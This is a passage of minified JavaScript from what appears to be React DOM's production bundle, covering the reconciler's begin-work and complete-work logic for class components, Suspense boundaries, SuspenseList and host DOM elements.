  do {
      var t;
      if ((t = e.tag === 13) && (t = e.memoizedState,
      t = t !== null ? t.dehydrated !== null : !0),
      t)
          return e;
      e = e.return
  } while (e !== null);
  return null
}
function Uu(e, t, n, r, l) {
  return e.mode & 1 ? (e.flags |= 65536,
  e.lanes = l,
  e) : (e === t ? e.flags |= 65536 : (e.flags |= 128,
  n.flags |= 131072,
  n.flags &= -52805,
  n.tag === 1 && (n.alternate === null ? n.tag = 17 : (t = Ye(-1, 1),
  t.tag = 2,
  dt(n, t, 1))),
  n.lanes |= 1),
  e)
}
var _f = be.ReactCurrentOwner
, he = !1;
function ae(e, t, n, r) {
  t.child = e === null ? ya(t, null, n, r) : sn(t, e.child, n, r)
}
function $u(e, t, n, r, l) {
  n = n.render;
  var i = t.ref;
  return nn(t, l),
  r = Lo(e, t, n, r, i, l),
  n = To(),
  e !== null && !he ? (t.updateQueue = e.updateQueue,
  t.flags &= -2053,
  e.lanes &= ~l,
  qe(e, t, l)) : (D && n && go(t),
  t.flags |= 1,
  ae(e, t, r, l),
  t.child)
}
function Vu(e, t, n, r, l) {
  if (e === null) {
      var i = n.type;
      return typeof i == "function" && !$o(i) && i.defaultProps === void 0 && n.compare === null && n.defaultProps === void 0 ? (t.tag = 15,
      t.type = i,
      Wa(e, t, i, r, l)) : (e = Fr(n.type, null, r, t, t.mode, l),
      e.ref = t.ref,
      e.return = t,
      t.child = e)
  }
  if (i = e.child,
  !(e.lanes & l)) {
      var o = i.memoizedProps;
      if (n = n.compare,
      n = n !== null ? n : Bn,
      n(o, r) && e.ref === t.ref)
          return qe(e, t, l)
  }
  return t.flags |= 1,
  e = mt(i, r),
  e.ref = t.ref,
  e.return = t,
  t.child = e
}
function Wa(e, t, n, r, l) {
  if (e !== null) {
      var i = e.memoizedProps;
      if (Bn(i, r) && e.ref === t.ref)
          if (he = !1,
          t.pendingProps = r = i,
          (e.lanes & l) !== 0)
              e.flags & 131072 && (he = !0);
          else
              return t.lanes = e.lanes,
              qe(e, t, l)
  }
  return Ai(e, t, n, r, l)
}
function Qa(e, t, n) {
  var r = t.pendingProps
    , l = r.children
    , i = e !== null ? e.memoizedState : null;
  if (r.mode === "hidden")
      if (!(t.mode & 1))
          t.memoizedState = {
              baseLanes: 0,
              cachePool: null,
              transitions: null
          },
          M(Zt, we),
          we |= n;
      else {
          if (!(n & 1073741824))
              return e = i !== null ? i.baseLanes | n : n,
              t.lanes = t.childLanes = 1073741824,
              t.memoizedState = {
                  baseLanes: e,
                  cachePool: null,
                  transitions: null
              },
              t.updateQueue = null,
              M(Zt, we),
              we |= e,
              null;
          t.memoizedState = {
              baseLanes: 0,
              cachePool: null,
              transitions: null
          },
          r = i !== null ? i.baseLanes : n,
          M(Zt, we),
          we |= r
      }
  else
      i !== null ? (r = i.baseLanes | n,
      t.memoizedState = null) : r = n,
      M(Zt, we),
      we |= r;
  return ae(e, t, l, n),
  t.child
}
function Ka(e, t) {
  var n = t.ref;
  (e === null && n !== null || e !== null && e.ref !== n) && (t.flags |= 512,
  t.flags |= 2097152)
}
function Ai(e, t, n, r, l) {
  var i = ge(n) ? zt : ue.current;
  return i = on(t, i),
  nn(t, l),
  n = Lo(e, t, n, r, i, l),
  r = To(),
  e !== null && !he ? (t.updateQueue = e.updateQueue,
  t.flags &= -2053,
  e.lanes &= ~l,
  qe(e, t, l)) : (D && r && go(t),
  t.flags |= 1,
  ae(e, t, n, l),
  t.child)
}
function Hu(e, t, n, r, l) {
  if (ge(n)) {
      var i = !0;
      Xr(t)
  } else
      i = !1;
  if (nn(t, l),
  t.stateNode === null)
      Rr(e, t),
      Va(t, n, r),
      Mi(t, n, r, l),
      r = !0;
  else if (e === null) {
      var o = t.stateNode
        , u = t.memoizedProps;
      o.props = u;
      var s = o.context
        , d = n.contextType;
      typeof d == "object" && d !== null ? d = Le(d) : (d = ge(n) ? zt : ue.current,
      d = on(t, d));
      var v = n.getDerivedStateFromProps
        , h = typeof v == "function" || typeof o.getSnapshotBeforeUpdate == "function";
      h || typeof o.UNSAFE_componentWillReceiveProps != "function" && typeof o.componentWillReceiveProps != "function" || (u !== r || s !== d) && Fu(t, o, r, d),
      nt = !1;
      var m = t.memoizedState;
      o.state = m,
      qr(t, r, o, l),
      s = t.memoizedState,
      u !== r || m !== s || ve.current || nt ? (typeof v == "function" && (Oi(t, n, v, r),
      s = t.memoizedState),
      (u = nt || Mu(t, n, u, r, m, s, d)) ? (h || typeof o.UNSAFE_componentWillMount != "function" && typeof o.componentWillMount != "function" || (typeof o.componentWillMount == "function" && o.componentWillMount(),
      typeof o.UNSAFE_componentWillMount == "function" && o.UNSAFE_componentWillMount()),
      typeof o.componentDidMount == "function" && (t.flags |= 4194308)) : (typeof o.componentDidMount == "function" && (t.flags |= 4194308),
      t.memoizedProps = r,
      t.memoizedState = s),
      o.props = r,
      o.state = s,
      o.context = d,
      r = u) : (typeof o.componentDidMount == "function" && (t.flags |= 4194308),
      r = !1)
  } else {
      o = t.stateNode,
      xa(e, t),
      u = t.memoizedProps,
      d = t.type === t.elementType ? u : Ie(t.type, u),
      o.props = d,
      h = t.pendingProps,
      m = o.context,
      s = n.contextType,
      typeof s == "object" && s !== null ? s = Le(s) : (s = ge(n) ? zt : ue.current,
      s = on(t, s));
      var w = n.getDerivedStateFromProps;
      (v = typeof w == "function" || typeof o.getSnapshotBeforeUpdate == "function") || typeof o.UNSAFE_componentWillReceiveProps != "function" && typeof o.componentWillReceiveProps != "function" || (u !== h || m !== s) && Fu(t, o, r, s),
      nt = !1,
      m = t.memoizedState,
      o.state = m,
      qr(t, r, o, l);
      var x = t.memoizedState;
      u !== h || m !== x || ve.current || nt ? (typeof w == "function" && (Oi(t, n, w, r),
      x = t.memoizedState),
      (d = nt || Mu(t, n, d, r, m, x, s) || !1) ? (v || typeof o.UNSAFE_componentWillUpdate != "function" && typeof o.componentWillUpdate != "function" || (typeof o.componentWillUpdate == "function" && o.componentWillUpdate(r, x, s),
      typeof o.UNSAFE_componentWillUpdate == "function" && o.UNSAFE_componentWillUpdate(r, x, s)),
      typeof o.componentDidUpdate == "function" && (t.flags |= 4),
      typeof o.getSnapshotBeforeUpdate == "function" && (t.flags |= 1024)) : (typeof o.componentDidUpdate != "function" || u === e.memoizedProps && m === e.memoizedState || (t.flags |= 4),
      typeof o.getSnapshotBeforeUpdate != "function" || u === e.memoizedProps && m === e.memoizedState || (t.flags |= 1024),
      t.memoizedProps = r,
      t.memoizedState = x),
      o.props = r,
      o.state = x,
      o.context = s,
      r = d) : (typeof o.componentDidUpdate != "function" || u === e.memoizedProps && m === e.memoizedState || (t.flags |= 4),
      typeof o.getSnapshotBeforeUpdate != "function" || u === e.memoizedProps && m === e.memoizedState || (t.flags |= 1024),
      r = !1)
  }
  return Di(e, t, n, r, i, l)
}
function Di(e, t, n, r, l, i) {
  Ka(e, t);
  var o = (t.flags & 128) !== 0;
  if (!r && !o)
      return l && _u(t, n, !1),
      qe(e, t, i);
  r = t.stateNode,
  _f.current = t;
  var u = o && typeof n.getDerivedStateFromError != "function" ? null : r.render();
  return t.flags |= 1,
  e !== null && o ? (t.child = sn(t, e.child, null, i),
  t.child = sn(t, null, u, i)) : ae(e, t, u, i),
  t.memoizedState = r.state,
  l && _u(t, n, !0),
  t.child
}
function Xa(e) {
  var t = e.stateNode;
  t.pendingContext ? ju(e, t.pendingContext, t.pendingContext !== t.context) : t.context && ju(e, t.context, !1),
  Co(e, t.containerInfo)
}
function Bu(e, t, n, r, l) {
  return un(),
  wo(l),
  t.flags |= 256,
  ae(e, t, n, r),
  t.child
}
var Ui = {
  dehydrated: null,
  treeContext: null,
  retryLane: 0
};
function $i(e) {
  return {
      baseLanes: e,
      cachePool: null,
      transitions: null
  }
}
function Ya(e, t, n) {
  var r = t.pendingProps, l = $.current, i = !1, o = (t.flags & 128) !== 0, u;
  if ((u = o) || (u = e !== null && e.memoizedState === null ? !1 : (l & 2) !== 0),
  u ? (i = !0,
  t.flags &= -129) : (e === null || e.memoizedState !== null) && (l |= 1),
  M($, l & 1),
  e === null)
      return Ii(t),
      e = t.memoizedState,
      e !== null && (e = e.dehydrated,
      e !== null) ? (t.mode & 1 ? e.data === "$!" ? t.lanes = 8 : t.lanes = 1073741824 : t.lanes = 1,
      null) : (o = r.children,
      e = r.fallback,
      i ? (r = t.mode,
      i = t.child,
      o = {
          mode: "hidden",
          children: o
      },
      !(r & 1) && i !== null ? (i.childLanes = 0,
      i.pendingProps = o) : i = yl(o, r, 0, null),
      e = Tt(e, r, n, null),
      i.return = t,
      e.return = t,
      i.sibling = e,
      t.child = i,
      t.child.memoizedState = $i(n),
      t.memoizedState = Ui,
      e) : Ro(t, o));
  if (l = e.memoizedState,
  l !== null && (u = l.dehydrated,
  u !== null))
      return Pf(e, t, o, r, u, l, n);
  if (i) {
      i = r.fallback,
      o = t.mode,
      l = e.child,
      u = l.sibling;
      var s = {
          mode: "hidden",
          children: r.children
      };
      return !(o & 1) && t.child !== l ? (r = t.child,
      r.childLanes = 0,
      r.pendingProps = s,
      t.deletions = null) : (r = mt(l, s),
      r.subtreeFlags = l.subtreeFlags & 14680064),
      u !== null ? i = mt(u, i) : (i = Tt(i, o, n, null),
      i.flags |= 2),
      i.return = t,
      r.return = t,
      r.sibling = i,
      t.child = r,
      r = i,
      i = t.child,
      o = e.child.memoizedState,
      o = o === null ? $i(n) : {
          baseLanes: o.baseLanes | n,
          cachePool: null,
          transitions: o.transitions
      },
      i.memoizedState = o,
      i.childLanes = e.childLanes & ~n,
      t.memoizedState = Ui,
      r
  }
  return i = e.child,
  e = i.sibling,
  r = mt(i, {
      mode: "visible",
      children: r.children
  }),
  !(t.mode & 1) && (r.lanes = n),
  r.return = t,
  r.sibling = null,
  e !== null && (n = t.deletions,
  n === null ? (t.deletions = [e],
  t.flags |= 16) : n.push(e)),
  t.child = r,
  t.memoizedState = null,
  r
}
function Ro(e, t) {
  return t = yl({
      mode: "visible",
      children: t
  }, e.mode, 0, null),
  t.return = e,
  e.child = t
}
function Sr(e, t, n, r) {
  return r !== null && wo(r),
  sn(t, e.child, null, n),
  e = Ro(t, t.pendingProps.children),
  e.flags |= 2,
  t.memoizedState = null,
  e
}
function Pf(e, t, n, r, l, i, o) {
  if (n)
      return t.flags & 256 ? (t.flags &= -257,
      r = Xl(Error(y(422))),
      Sr(e, t, o, r)) : t.memoizedState !== null ? (t.child = e.child,
      t.flags |= 128,
      null) : (i = r.fallback,
      l = t.mode,
      r = yl({
          mode: "visible",
          children: r.children
      }, l, 0, null),
      i = Tt(i, l, o, null),
      i.flags |= 2,
      r.return = t,
      i.return = t,
      r.sibling = i,
      t.child = r,
      t.mode & 1 && sn(t, e.child, null, o),
      t.child.memoizedState = $i(o),
      t.memoizedState = Ui,
      i);
  if (!(t.mode & 1))
      return Sr(e, t, o, null);
  if (l.data === "$!") {
      if (r = l.nextSibling && l.nextSibling.dataset,
      r)
          var u = r.dgst;
      return r = u,
      i = Error(y(419)),
      r = Xl(i, r, void 0),
      Sr(e, t, o, r)
  }
  if (u = (o & e.childLanes) !== 0,
  he || u) {
      if (r = b,
      r !== null) {
          switch (o & -o) {
          case 4:
              l = 2;
              break;
          case 16:
              l = 8;
              break;
          case 64:
          case 128:
          case 256:
          case 512:
          case 1024:
          case 2048:
          case 4096:
          case 8192:
          case 16384:
          case 32768:
          case 65536:
          case 131072:
          case 262144:
          case 524288:
          case 1048576:
          case 2097152:
          case 4194304:
          case 8388608:
          case 16777216:
          case 33554432:
          case 67108864:
              l = 32;
              break;
          case 536870912:
              l = 268435456;
              break;
          default:
              l = 0
          }
          l = l & (r.suspendedLanes | o) ? 0 : l,
          l !== 0 && l !== i.retryLane && (i.retryLane = l,
          Ze(e, l),
          Fe(r, e, l, -1))
      }
      return Uo(),
      r = Xl(Error(y(421))),
      Sr(e, t, o, r)
  }
  return l.data === "$?" ? (t.flags |= 128,
  t.child = e.child,
  t = Vf.bind(null, e),
  l._reactRetry = t,
  null) : (e = i.treeContext,
  xe = ct(l.nextSibling),
  Se = t,
  D = !0,
  Oe = null,
  e !== null && (Ce[je++] = Ke,
  Ce[je++] = Xe,
  Ce[je++] = It,
  Ke = e.id,
  Xe = e.overflow,
  It = t),
  t = Ro(t, r.children),
  t.flags |= 4096,
  t)
}
function Wu(e, t, n) {
  e.lanes |= t;
  var r = e.alternate;
  r !== null && (r.lanes |= t),
  Ri(e.return, t, n)
}
function Yl(e, t, n, r, l) {
  var i = e.memoizedState;
  i === null ? e.memoizedState = {
      isBackwards: t,
      rendering: null,
      renderingStartTime: 0,
      last: r,
      tail: n,
      tailMode: l
  } : (i.isBackwards = t,
  i.rendering = null,
  i.renderingStartTime = 0,
  i.last = r,
  i.tail = n,
  i.tailMode = l)
}
function Ja(e, t, n) {
  var r = t.pendingProps
    , l = r.revealOrder
    , i = r.tail;
  if (ae(e, t, r.children, n),
  r = $.current,
  r & 2)
      r = r & 1 | 2,
      t.flags |= 128;
  else {
      if (e !== null && e.flags & 128)
          e: for (e = t.child; e !== null; ) {
              if (e.tag === 13)
                  e.memoizedState !== null && Wu(e, n, t);
              else if (e.tag === 19)
                  Wu(e, n, t);
              else if (e.child !== null) {
                  e.child.return = e,
                  e = e.child;
                  continue
              }
              if (e === t)
                  break e;
              for (; e.sibling === null; ) {
                  if (e.return === null || e.return === t)
                      break e;
                  e = e.return
              }
              e.sibling.return = e.return,
              e = e.sibling
          }
      r &= 1
  }
  if (M($, r),
  !(t.mode & 1))
      t.memoizedState = null;
  else
      switch (l) {
      case "forwards":
          for (n = t.child,
          l = null; n !== null; )
              e = n.alternate,
              e !== null && br(e) === null && (l = n),
              n = n.sibling;
          n = l,
          n === null ? (l = t.child,
          t.child = null) : (l = n.sibling,
          n.sibling = null),
          Yl(t, !1, l, n, i);
          break;
      case "backwards":
          for (n = null,
          l = t.child,
          t.child = null; l !== null; ) {
              if (e = l.alternate,
              e !== null && br(e) === null) {
                  t.child = l;
                  break
              }
              e = l.sibling,
              l.sibling = n,
              n = l,
              l = e
          }
          Yl(t, !0, n, null, i);
          break;
      case "together":
          Yl(t, !1, null, null, void 0);
          break;
      default:
          t.memoizedState = null
      }
  return t.child
}
function Rr(e, t) {
  !(t.mode & 1) && e !== null && (e.alternate = null,
  t.alternate = null,
  t.flags |= 2)
}
function qe(e, t, n) {
  if (e !== null && (t.dependencies = e.dependencies),
  Ot |= t.lanes,
  !(n & t.childLanes))
      return null;
  if (e !== null && t.child !== e.child)
      throw Error(y(153));
  if (t.child !== null) {
      for (e = t.child,
      n = mt(e, e.pendingProps),
      t.child = n,
      n.return = t; e.sibling !== null; )
          e = e.sibling,
          n = n.sibling = mt(e, e.pendingProps),
          n.return = t;
      n.sibling = null
  }
  return t.child
}
function Lf(e, t, n) {
  switch (t.tag) {
  case 3:
      Xa(t),
      un();
      break;
  case 5:
      Sa(t);
      break;
  case 1:
      ge(t.type) && Xr(t);
      break;
  case 4:
      Co(t, t.stateNode.containerInfo);
      break;
  case 10:
      var r = t.type._context
        , l = t.memoizedProps.value;
      M(Gr, r._currentValue),
      r._currentValue = l;
      break;
  case 13:
      if (r = t.memoizedState,
      r !== null)
          return r.dehydrated !== null ? (M($, $.current & 1),
          t.flags |= 128,
          null) : n & t.child.childLanes ? Ya(e, t, n) : (M($, $.current & 1),
          e = qe(e, t, n),
          e !== null ? e.sibling : null);
      M($, $.current & 1);
      break;
  case 19:
      if (r = (n & t.childLanes) !== 0,
      e.flags & 128) {
          if (r)
              return Ja(e, t, n);
          t.flags |= 128
      }
      if (l = t.memoizedState,
      l !== null && (l.rendering = null,
      l.tail = null,
      l.lastEffect = null),
      M($, $.current),
      r)
          break;
      return null;
  case 22:
  case 23:
      return t.lanes = 0,
      Qa(e, t, n)
  }
  return qe(e, t, n)
}
var Ga, Vi, Za, qa;
Ga = function(e, t) {
  for (var n = t.child; n !== null; ) {
      if (n.tag === 5 || n.tag === 6)
          e.appendChild(n.stateNode);
      else if (n.tag !== 4 && n.child !== null) {
          n.child.return = n,
          n = n.child;
          continue
      }
      if (n === t)
          break;
      for (; n.sibling === null; ) {
          if (n.return === null || n.return === t)
              return;
          n = n.return
      }
      n.sibling.return = n.return,
      n = n.sibling
  }
}
;
Vi = function() {}
;
Za = function(e, t, n, r) {
  var l = e.memoizedProps;
  if (l !== r) {
      e = t.stateNode,
      Pt(He.current);
      var i = null;
      switch (n) {
      case "input":
          l = ai(e, l),
          r = ai(e, r),
          i = [];
          break;
      case "select":
          l = H({}, l, {
              value: void 0
          }),
          r = H({}, r, {
              value: void 0
          }),
          i = [];
          break;
      case "textarea":
          l = fi(e, l),
          r = fi(e, r),
          i = [];
          break;
      default:
          typeof l.onClick != "function" && typeof r.onClick == "function" && (e.onclick = Qr)
      }
      mi(n, r);
      var o;
      n = null;
      for (d in l)
          if (!r.hasOwnProperty(d) && l.hasOwnProperty(d) && l[d] != null)
              if (d === "style") {
                  var u = l[d];
                  for (o in u)
                      u.hasOwnProperty(o) && (n || (n = {}),
                      n[o] = "")
              } else
                  d !== "dangerouslySetInnerHTML" && d !== "children" && d !== "suppressContentEditableWarning" && d !== "suppressHydrationWarning" && d !== "autoFocus" && (Fn.hasOwnProperty(d) ? i || (i = []) : (i = i || []).push(d, null));
      for (d in r) {
          var s = r[d];
          if (u = l != null ? l[d] : void 0,
          r.hasOwnProperty(d) && s !== u && (s != null || u != null))
              if (d === "style")
                  if (u) {
                      for (o in u)
                          !u.hasOwnProperty(o) || s && s.hasOwnProperty(o) || (n || (n = {}),
                          n[o] = "");
                      for (o in s)
                          s.hasOwnProperty(o) && u[o] !== s[o] && (n || (n = {}),
                          n[o] = s[o])
                  } else
                      n || (i || (i = []),
                      i.push(d, n)),
                      n = s;
              else
                  d === "dangerouslySetInnerHTML" ? (s = s ? s.__html : void 0,
                  u = u ? u.__html : void 0,
                  s != null && u !== s && (i = i || []).push(d, s)) : d === "children" ? typeof s != "string" && typeof s != "number" || (i = i || []).push(d, "" + s) : d !== "suppressContentEditableWarning" && d !== "suppressHydrationWarning" && (Fn.hasOwnProperty(d) ? (s != null && d === "onScroll" && F("scroll", e),
                  i || u === s || (i = [])) : (i = i || []).push(d, s))
      }
      n && (i = i || []).push("style", n);
      var d = i;
      (t.updateQueue = d) && (t.flags |= 4)
  }
}
;
qa = function(e, t, n, r) {
  n !== r && (t.flags |= 4)
}
;
function Sn(e, t) {
  if (!D)
      switch (e.tailMode) {
      case "hidden":
          t = e.tail;
          for (var n = null; t !== null; )
              t.alternate !== null && (n = t),
              t = t.sibling;
          n === null ? e.tail = null : n.sibling = null;
          break;
      case "collapsed":
          n = e.tail;
          for (var r = null; n !== null; )
              n.alternate !== null && (r = n),
              n = n.sibling;
          r === null ? t || e.tail === null ? e.tail = null : e.tail.sibling = null : r.sibling = null
      }
}
function ie(e) {
  var t = e.alternate !== null && e.alternate.child === e.child
    , n = 0
    , r = 0;
  if (t)
      for (var l = e.child; l !== null; )
          n |= l.lanes | l.childLanes,
          r |= l.subtreeFlags & 14680064,
          r |= l.flags & 14680064,
          l.return = e,
          l = l.sibling;
  else
      for (l = e.child; l !== null; )
          n |= l.lanes | l.childLanes,
          r |= l.subtreeFlags,
          r |= l.flags,
          l.return = e,
          l = l.sibling;
  return e.subtreeFlags |= r,
  e.childLanes = n,
  t
}
function Tf(e, t, n) {
  var r = t.pendingProps;
  switch (yo(t),
  t.tag) {
  case 2:
  case 16:
  case 15:
  case 0:
  case 11:
  case 7:
  case 8:
  case 12:
  case 9:
  case 14:
      return ie(t),
      null;
  case 1:
      return ge(t.type) && Kr(),
      ie(t),
      null;
  case 3:
      return r = t.stateNode,
      an(),
      A(ve),
      A(ue),
      _o(),
      r.pendingContext && (r.context = r.pendingContext,
      r.pendingContext = null),
      (e === null || e.child === null) && (wr(t) ? t.flags |= 4 : e === null || e.memoizedState.isDehydrated && !(t.flags & 256) || (t.flags |= 1024,
      Oe !== null && (Ji(Oe),
      Oe = null))),
      Vi(e, t),
      ie(t),
      null;
  case 5:
      jo(t);
      var l = Pt(Yn.current);
      if (n = t.type,
      e !== null && t.stateNode != null)
          Za(e, t, n, r, l),
          e.ref !== t.ref && (t.flags |= 512,
          t.flags |= 2097152);
      else {
          if (!r) {
              if (t.stateNode === null)
                  throw Error(y(166));
              return ie(t),
              null
          }
          if (e = Pt(He.current),
          wr(t)) {
              r = t.stateNode,
              n = t.type;
              var i = t.memoizedProps;
              switch (r[$e] = t,
              r[Kn] = i,
              e = (t.mode & 1) !== 0,
              n) {
              case "dialog":
                  F("cancel", r),
                  F("close", r);
                  break;
              case "iframe":
              case "object":
              case "embed":
                  F("load", r);
                  break;
              case "video":
              case "audio":
                  for (l = 0; l < jn.length; l++)
                      F(jn[l], r);
                  break;
              case "source":
                  F("error", r);
                  break;
              case "img":
              case "image":
              case "link":
                  F("error", r),
                  F("load", r);
                  break;
              case "details":
                  F("toggle", r);
                  break;
              case "input":
                  bo(r, i),
                  F("invalid", r);
                  break;
              case "select":
                  r._wrapperState = {
                      wasMultiple: !!i.multiple
                  },
                  F("invalid", r);
                  break;
              case "textarea":
                  tu(r, i),
                  F("invalid", r)
              }
              mi(n, i),
              l = null;
              for (var o in i)
                  if (i.hasOwnProperty(o)) {
                      var u = i[o];
                      o === "children" ? typeof u == "string" ? r.textContent !== u && (i.suppressHydrationWarning !== !0 && yr(r.textContent, u, e),
                      l = ["children", u]) : typeof u == "number" && r.textContent !== "" + u && (i.suppressHydrationWarning !== !0 && yr(r.textContent, u, e),
                      l = ["children", "" + u]) : Fn.hasOwnProperty(o) && u != null && o === "onScroll" && F("scroll", r)
                  }
              switch (n) {
              case "input":
                  cr(r),
                  eu(r, i, !0);
                  break;
              case "textarea":
                  cr(r),
                  nu(r);
                  break;
              case "select":
              case "option":
                  break;
              default:
                  typeof i.onClick == "function" && (r.onclick = Qr)
              }
              r = l,
              t.updateQueue = r,
              r !== null && (t.flags |= 4)
          } else {
              o = l.nodeType === 9 ? l : l.ownerDocument,
              e === "http://www.w3.org/1999/xhtml" && (e = js(n)),
              e === "http://www.w3.org/1999/xhtml" ? n === "script" ? (e = o.createElement("div"),
              e.innerHTML = "<script><\/script>",
              e = e.removeChild(e.firstChild)) : typeof r.is == "string" ? e = o.createElement(n, {
                  is: r.is
              }) : (e = o.createElement(n),
              n === "select" && (o = e,
              r.multiple ? o.multiple = !0 : r.size && (o.size = r.size))) : e = o.createElementNS(e, n),
              e[$e] = t,
              e[Kn] = r,
              Ga(e, t, !1, !1),
              t.stateNode = e;
              e: {
                  switch (o = hi(n, r),
                  n) {
                  case "dialog":
                      F("cancel", e),
                      F("close", e),
                      l = r;
                      break;
                  case "iframe":
                  case "object":
                  case "embed":
                      F("load", e),
                      l = r;
                      break;
                  case "video":
                  case "audio":
                      for (l = 0; l < jn.length; l++)
                          F(jn[l], e);
                      l = r;
                      break;
                  case "source":
                      F("error", e),
                      l = r;
                      break;
                  case "img":
                  case "image":
                  case "link":
                      F("error", e),
                      F("load", e),
                      l = r;
                      break;
                  case "details":
                      F("toggle", e),
                      l = r;
                      break;
                  case "input":
                      bo(e, r),
                      l = ai(e, r),
                      F("invalid", e);
                      break;
                  case "option":
                      l = r;
                      break;
                  case "select":
                      e._wrapperState = {
                          wasMultiple: !!r.multiple
                      },
                      l = H({}, r, {
                          value: void 0
                      }),
                      F("invalid", e);
                      break;
                  case "textarea":
                      tu(e, r),
                      l = fi(e, r),
                      F("invalid", e);
                      break;
                  default:
                      l = r
                  }
                  mi(n, l),
                  u = l;
                  for (i in u)
                      if (u.hasOwnProperty(i)) {
                          var s = u[i];
                          i === "style" ? Ls(e, s) : i === "dangerouslySetInnerHTML" ? (s = s ? s.__html : void 0,
                          s != null && _s(e, s)) : i === "children" ? typeof s == "string" ? (n !== "textarea" || s !== "") && An(e, s) : typeof s == "number" && An(e, "" + s) : i !== "suppressContentEditableWarning" && i !== "suppressHydrationWarning" && i !== "autoFocus" && (Fn.hasOwnProperty(i) ? s != null && i === "onScroll" && F("scroll", e) : s != null && no(e, i, s, o))
                      }
                  switch (n) {
                  case "input":
                      cr(e),
                      eu(e, r, !1);
                      break;
                  case "textarea":
                      cr(e),
                      nu(e);
                      break;
                  case "option":
                      r.value != null && e.setAttribute("value", "" + ht(r.value));
                      break;
                  case "select":
                      e.multiple = !!r.multiple,
                      i = r.value,
                      i != null ? qt(e, !!r.multiple, i, !1) : r.defaultValue != null && qt(e, !!r.multiple, r.defaultValue, !0);
                      break;
                  default:
                      typeof l.onClick == "function" && (e.onclick = Qr)
                  }
                  switch (n) {
                  case "button":
                  case "input":
                  case "select":
                  case "textarea":
                      r = !!r.autoFocus;
                      break e;
                  case "img":
                      r = !0;
                      break e;
                  default:
                      r = !1
                  }
              }
              r && (t.flags |= 4)
          }
          t.ref !== null && (t.flags |= 512,
          t.flags |= 2097152)
      }
      return ie(t),
      null;
  case 6:
      if (e && t.stateNode != null)
          qa(e, t, e.memoizedProps, r);
      else {
          if (typeof r != "string" && t.stateNode === null)
              throw Error(y(166));
          if (n = Pt(Yn.current),
          Pt(He.current),
          wr(t)) {
              if (r = t.stateNode,
              n = t.memoizedProps,
              r[$e] = t,
              (i = r.nodeValue !== n) && (e = Se,
              e !== null))
                  switch (e.tag) {
                  case 3:
                      yr(r.nodeValue, n, (e.mode & 1) !== 0);
                      break;
                  case 5:
                      e.memoizedProps.suppressHydrationWarning !== !0 && yr(r.nodeValue, n, (e.mode & 1) !== 0)
                  }
              i && (t.flags |= 4)
          } else
              r = (n.nodeType === 9 ? n : n.ownerDocument).createTextNode(r),
              r[$e] = t,
              t.stateNode = r
      }
      return ie(t),
      null;
  case 13:
      if (A($),
      r = t.memoizedState,
      e === null || e.memoizedState !== null && e.memoizedState.dehydrated !== null) {
          if (D && xe !== null && t.mode & 1 && !(t.flags & 128))
              va(),
              un(),
              t.flags |= 98560,
              i = !1;
          else if (i = wr(t),
          r !== null && r.dehydrated !== null) {
              if (e === null) {
                  if (!i)
                      throw Error(y(318));
                  if (i = t.memoizedState,
                  i = i !== null ? i.dehydrated : null,
                  !i)
                      throw Error(y(317));
                  i[$e] = t
              } else
                  un(),
                  !(t.flags & 128) && (t.memoizedState = null),
                  t.flags |= 4;
              ie(t),
              i = !1
          } else
              Oe !== null && (Ji(Oe),
              Oe = null),
              i = !0;
          if (!i)
              return t.flags & 65536 ? t : null
      }
      return t.flags & 128 ? (t.lanes = n,
      t) : (r = r !== null,
      r !== (e !== null && e.memoizedState !== null) && r && (t.child.flags |= 8192,
      t.mode & 1 && (e === null || $.current & 1 ? G === 0 && (G = 3) : Uo())),
      t.updateQueue !== null && (t.flags |= 4),
      ie(t),
      null);
  case 4:
      return an(),
      Vi(e, t),
      e === null && Wn(t.stateNode.containerInfo),
      ie(t),
      null;
  case 10:
      return ko(t.type._context),
      ie(t),
      null;
  case 17:
      return ge(t.type) && Kr(),
      ie(t),
      null;
  case 19:
      if (A($),
      i = t.memoizedState,
      i === null)
          return ie(t),
          null;
      if (r = (t.flags & 128) !== 0,
      o = i.rendering,
      o === null)
          if (r)
              Sn(i, !1);
          else {
              if (G !== 0 || e !== null && e.flags & 128)
                  for (e = t.child; e !== null; ) {
                      if (o = br(e),
                      o !== null) {
                          for (t.flags |= 128,
                          Sn(i, !1),
                          r = o.updateQueue,
                          r !== null && (t.updateQueue = r,
                          t.flags |= 4),
                          t.subtreeFlags = 0,
                          r = n,
                          n = t.child; n !== null; )
                              i = n,
                              e = r,
                              i.flags &= 14680066,
                              o = i.alternate,
                              o === null ? (i.childLanes = 0,
                              i.lanes = e,
                              i.child = null,
                              i.subtreeFlags = 0,
                              i.memoizedProps = null,
                              i.memoizedState = null,
                              i.updateQueue = null,
                              i.dependencies = null,
                              i.stateNode = null) : (i.childLanes = o.childLanes,
                              i.lanes = o.lanes,
                              i.child = o.child,
                              i.subtreeFlags = 0,
                              i.deletions = null,
                              i.memoizedProps = o.memoizedProps,
                              i.memoizedState = o.memoizedState,
                              i.updateQueue = o.updateQueue,
                              i.type = o.type,
                              e = o.dependencies,
                              i.dependencies = e === null ? null : {
                                  lanes: e.lanes,
                                  firstContext: e.firstContext
                              }),
                              n = n.sibling;
                          return M($, $.current & 1 | 2),
                          t.child
                      }
                      e = e.sibling
                  }
              i.tail !== null && Q() > dn && (t.flags |= 128,
              r = !0,
              Sn(i, !1),
              t.lanes = 4194304)
          }
      else {
          if (!r)
              if (e = br(o),
              e !== null) {
                  if (t.flags |= 128,
                  r = !0,
                  n = e.updateQueue,
                  n !== null && (t.updateQueue = n,
                  t.flags |= 4),
                  Sn(i, !0),
                  i.tail === null && i.tailMode === "hidden" && !o.alternate && !D)
                      return ie(t),
                      null
              } else
                  2 * Q() - i.renderingStartTime > dn && n !== 1073741824 && (t.flags |= 128,
                  r = !0,
                  Sn(i, !1),
                  t.lanes = 4194304);
          i.isBackwards ? (o.sibling = t.child,
          t.child = o) : (n = i.last,
          n !== null ? n.sibling = o : t.child = o,
          i.last = o)
      }
      return i.tail !== null ? (t = i.tail,
      i.rendering = t,
      i.tail = t.sibling,
      i.renderingStartTime = Q(),
      t.sibling = null,
      n = $.current,
      M($, r ? n & 1 | 2 : n & 1),
      t) : (ie(t),
      null);
  case 22:
  case 23:
      return Do(),
      r = t.memoizedState !== null,
      e !== null && e.memoizedState !== null !== r && (t.flags |= 8192),
      r && t.mode & 1 ? we & 1073741824 && (ie(t),
      t.subtreeFlags & 6 && (t.flags |= 8192)) : ie(t),
      null;
  case 24:
      return null;
  case 25:
      return null
  }
  throw Error(y(156, t.tag))
}
function zf(e, t) {
  switch (yo(t),
  t.tag) {
  case 1:
      return ge(t.type) && Kr(),
      e = t.flags,
